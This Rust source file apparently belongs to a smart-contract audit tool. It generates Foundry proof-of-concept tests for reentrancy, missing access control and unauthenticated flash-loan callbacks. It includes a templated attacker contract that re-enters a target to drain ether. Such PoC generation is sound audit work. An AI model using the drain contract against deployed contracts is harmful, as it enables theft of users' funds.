//! Foundry proof-of-concept test generators.

use serde_json::{Value, json};

pub(super) fn reentrancy_test(target: &str, function: &str, target_path: &str) -> Value {
    let attacker = reentrancy_attacker(target, function);
    let source = format!(
        r#"// SPDX-License-Identifier: UNLICENSED
// Foundry PoC — reentrancy on {target}.{function}
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "{target_path}";

{attacker}

contract Test_{function} is Test {{
    {target} target;
    ReentrancyAttacker attacker;

    function setUp() public {{
        target = new {target}();
        attacker = new ReentrancyAttacker(address(target));
        vm.deal(address(attacker), 10 ether);
    }}

    function test_reentrancy_drains_target() public {{
        // Prime target with 50 ether
        vm.deal(address(target), 50 ether);
        uint256 beforeAttack = address(target).balance;

        attacker.attack{{value: 1 ether}}();

        // If the bug is real, target is drained to well below its initial balance
        assertLt(address(target).balance, beforeAttack - 3 ether, "no reentrancy drain");
    }}
}}
"#
    );
    json!({"path": format!("test/{target}_Reentrancy.t.sol"), "source": source})
}

fn reentrancy_attacker(target: &str, function: &str) -> String {
    format!(
        r#"contract ReentrancyAttacker {{
    {target} public target;
    uint256 public count;

    constructor(address _t) payable {{
        target = {target}(_t);
    }}

    function attack() external payable {{
        target.{function}{{value: msg.value}}();
    }}

    receive() external payable {{
        if (count < 3) {{
            count++;
            // Re-enter while target's state is not yet updated
            target.{function}();
        }}
    }}
}}"#
    )
}

pub(super) fn access_control_test(target: &str, function: &str, target_path: &str) -> Value {
    let source = format!(
        r#"// SPDX-License-Identifier: UNLICENSED
// Foundry PoC — unauthorised call of {target}.{function}
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "{target_path}";

contract Test_AccessControl is Test {{
    {target} target;
    address constant ATTACKER = address(0xBADC0DE);

    function setUp() public {{
        target = new {target}();
    }}

    function test_unauthorised_call_reverts() public {{
        vm.startPrank(ATTACKER);
        // EXPECTATION: call should revert with access-control error.
        // Fail if the unauthorised call succeeds.
        vm.expectRevert();
        target.{function}();
        vm.stopPrank();
    }}
}}
"#
    );
    json!({"path": format!("test/{target}_Access.t.sol"), "source": source})
}

pub(super) fn flashloan_test(target: &str, target_path: &str) -> Value {
    let source = format!(
        r#"// SPDX-License-Identifier: UNLICENSED
// Foundry PoC — flash loan callback auth on {target}
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "{target_path}";

contract Test_FlashLoanCallback is Test {{
    {target} target;
    address constant FAKE_POOL = address(0xCAFE);

    function setUp() public {{
        target = new {target}();
    }}

    function test_callback_requires_pool_initiator() public {{
        address[] memory assets = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory premiums = new uint256[](1);

        // Call the callback directly from a non-pool account with
        // initiator = attacker. Vulnerable contracts accept and execute.
        vm.prank(FAKE_POOL);
        bool ok = target.executeOperation(assets, amounts, premiums, msg.sender, bytes(""));
        assertTrue(ok, "callback accepted from non-pool context");
    }}
}}
"#
    );
    json!({"path": format!("test/{target}_FlashLoan.t.sol"), "source": source})
}
